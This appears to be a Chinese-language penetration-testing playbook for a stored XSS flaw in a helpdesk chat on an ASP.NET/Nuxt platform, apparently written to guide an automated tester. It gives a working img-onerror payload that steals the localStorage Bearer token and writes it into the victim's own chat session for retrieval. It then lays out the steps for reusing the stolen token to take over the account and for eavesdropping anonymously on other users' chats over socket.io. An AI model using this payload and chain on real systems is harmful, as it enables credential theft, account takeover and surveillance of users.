## 适用条件
- 目标：ASP.NET WebAPI 后端 + Nuxt 前端 SPA；社交通道（客服/订单聊天）消息以 `domProps:{innerHTML: formatMessageContent(body)}` 渲染
- 服务端对消息正文做 HTML 实体编码（`&lt;img …&gt;`），但前端存在 `decodeHtml()`（textarea+innerHTML 实现）把实体**解码回标签**再注入 —— 编码/解码相互抵消
- 平台把登录 Bearer 放在 `localStorage['auth_token']`（非 HttpOnly Cookie）
- 全站无 CSP

## 判据（三步定真伪）
1. 写入后 `GET history?id=<session>` 回读，body 是实体态 ⇒ 服务端编码正确
2. 生产页 DOM 出现真实 `img[src=x]` 元素 + `document.title` 被改写 + console 命中唯一串 ⇒ 前端解码抵消成立
3. 阴性对照：同一浏览器上下文打开列表页/不存在订单页，title 不变、console 零命中

## 利用链（从"能执行 JS"推进到"账号接管"的关键一步）
仅仅 `document.title=X` 只证明有 JS。真正的成败判据是**凭据能否落到可回读通道并被复用**：

```js
<img src=x onerror="
 var t=localStorage.getItem('auth_token')||'NONE';
 fetch('/api/v1/helpdesk/text',{method:'POST',
   headers:{'Content-Type':'application/json','Authorization':'Bearer '+t},
   body:JSON.stringify({SessionId:'<自己会话>',Text:'TOKENLEAK|'+t,Type:1})})
 .then(r=>{console.log('EXFIL_STATUS',r.status);return r.text()})
 .then(x=>{document.title='EXFILE_LEN_'+t.length});
">
```
- 写入接口只对 SessionId 做归属校验（向他人会话写返回 500 errcode 7），所以**外带必须借受害者自己能写的会话**（登录态下 fetch 自带其 token，写回其本人会话完全合法）
- 之后攻击者用 `GET /api/v1/helpdesk/history?id=<session>` 把 `TOKENLEAK|<token>` 取回
- 决定性验证：用**仅从 history 取出的 token**（不与磁盘凭据比对）请求 `/account/profile`，200 且回真实 email ⇒ 接管闭环成立

## 坑与注意
- 平台 mitm 代理对某些业务域 TLS 握手异常 ⇒ 必须 `curl --noproxy '*' --resolve <api-host>:443:<源站IP> -H 'Host: <api-host>'`
- history 响应首字节是 UTF-8 BOM，Python 需 `decode('utf-8-sig')`
- live socket `"m"` 帧里的 Body 仍是实体态，实体解码只发生在 history→chunk 的渲染路径；两条路径编码处理不一致，别据此判断"前端不解码"
- 载荷长期留存 ⇒ 受害者每次打开页面都重新中招，无需重复写入（持久化形态 = "自执行载荷 + 可回读外带通道"，在纯前端目标上比 webshell 更实际）
- 用窃得 token 在 CDN 前的后台继续浏览可能被 WAF 403（本机出口 IP 被封），但 API 侧不受影响 —— 报告里要写清"API 面已坐实、浏览器后台面受限"

## 配套放大面（同类产品常见）
- `chat.<domain>/status` 匿名 200 泄露在用会话 ID（含 AWS 内网 hostname、uptime、消息计数）
- `chat.<domain>/test` 是完整 socket.io 调试台：`io("/?chat="+chatId)` + `on("m")`，可订阅任意 chatId
- 匿名 socket 订阅（`/socket.io/?EIO=4&transport=polling&chat=<ChatId>` + `POST 40`）后可实时收到 `42["m",{Body,AuthorId,Author,SessionId,...}]` ⇒ 实时窃听

## 反面经验
- 只报"可执行任意 JS"价值有限；**拿到凭据并复用**才是可交付成果
- 跨用户注入通常被服务端归属校验挡住（本目标实测 500 errcode 7），不要在这上面耗轮次
- 纯前端目标不要硬找 webshell 落地点，写清"持久化上限 = 会话历史留存载荷"即可